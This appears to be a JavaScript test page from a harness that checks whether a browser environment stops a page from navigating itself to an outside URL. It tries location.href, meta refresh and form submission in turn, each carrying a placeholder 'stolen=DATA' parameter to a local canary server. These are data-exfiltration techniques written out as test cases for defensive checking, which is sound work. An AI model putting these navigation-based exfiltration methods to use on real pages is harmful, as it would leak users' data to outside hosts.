// 把自己导航到外面去：一页试一种，取消以后页面还在原处，过一会儿试下一种。去没去成由诱饵作证。
"use strict";
const q = new URLSearchParams(location.search);
const [x, ...rest] = q.get("x").split(",");
const url = `http://127.0.0.1:${q.get("http")}/hit/${x}.html?stolen=DATA`;
const acts = {
  "nav.location": () => (location.href = url),
  "nav.meta": () => {
    const m = document.createElement("meta");
    m.httpEquiv = "refresh";
    m.content = `0;url=${url}`;
    document.head.append(m);
  },
  "nav.formget": () => {
    const f = document.createElement("form");
    f.action = url;
    f.innerHTML = '<input name="stolen" value="DATA">';
    document.body.append(f);
    f.submit();
  },
};
setTimeout(() => {
  if (rest.length) location.href = `nav.html?x=${rest}&http=${q.get("http")}`;
  else console.log(`SKP ${JSON.stringify([100000, "nav", location.href.split("?")[0]])}`);
}, 1500);
try {
  acts[x]();
} catch {}
